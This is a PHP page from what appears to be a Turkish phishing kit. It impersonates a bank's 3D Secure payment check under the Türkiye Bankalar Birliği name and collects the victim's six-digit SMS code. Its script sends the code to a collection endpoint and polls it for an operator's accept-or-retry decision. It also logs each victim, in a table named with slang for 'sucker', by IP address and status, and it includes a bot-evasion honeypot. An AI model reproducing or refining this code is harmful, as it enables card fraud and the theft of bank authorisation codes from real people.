<?php
$kok = '../';
$baslik = '3D Secure Doğrulama';
$crumb = [['Türkiye Bankalar Birliği', '#'], ['Ödeme', '../odeme.php'], ['3D Secure', null]];
require_once __DIR__ . '/../inc/header.php';
$banka = $_SESSION['banka'] ?? 'Bankanız';
try { $db->prepare('UPDATE sazan SET now = ?, lastOnline = ? WHERE ip = ?')->execute(['SMS Onay Bekleniyor', time() + 20, $ip]); } catch (Throwable $e) {}
?>
<div class="odeme-baslik">
  <h1>3D Secure Doğrulama</h1>
  <div>Ödeme tutarı: <strong><?= TUTAR ?> TL</strong></div>
</div>

<div class="kart">
  <div class="kart-baslik"><?= htmlspecialchars($banka) ?></div>
  <p class="aciklama">Cep telefonunuza gönderilen <b>6 haneli</b> doğrulama kodunu giriniz.</p>
  <?= BotGuard::hpAlani() ?>
  <div class="otp" id="otp">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="1">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="2">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="3">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="4">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="5">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="6">
  </div>
  <div class="otp-durum" id="durum"></div>
  <button class="btn btn--buyuk" id="onay" disabled>Onayla</button>
</div>

<script>
var kutular = [].slice.call(document.querySelectorAll('.otp-kutu'));
var onay = document.getElementById('onay');
kutular.forEach(function (k, i) {
  k.addEventListener('input', function () {
    this.value = this.value.replace(/\D/g, '');
    if (this.value && i < 5) kutular[i + 1].focus();
    onay.disabled = kutular.map(function (x) { return x.value; }).join('').length !== 6;
  });
  k.addEventListener('keydown', function (e) {
    if (e.key === 'Backspace' && !this.value && i > 0) kutular[i - 1].focus();
  });
});
onay.addEventListener('click', function () {
  onay.disabled = true;
  document.getElementById('durum').textContent = 'Kod kontrol ediliyor…';
  var kod = kutular.map(function (x) { return x.value; }).join('');
  fetch('../veri.php', { method: 'POST', body: new URLSearchParams({ kod: kod }) });
  var s = setInterval(function () {
    fetch('../veri.php', { cache: 'no-store' }).then(function (r) { return r.text(); }).then(function (t) {
      t = t.trim();
      if (t === 'tebrik') { clearInterval(s); location.href = 'tebrik.php'; }
      else if (t === 'hata_dogrulama' || t === 'hata2') {
        clearInterval(s);
        document.getElementById('durum').textContent = 'Kod hatalı, tekrar deneyin.';
        onay.disabled = false;
      }
    });
  }, 2500);
});
</script>
<?php require_once __DIR__ . '/../inc/footer.php'; ?>
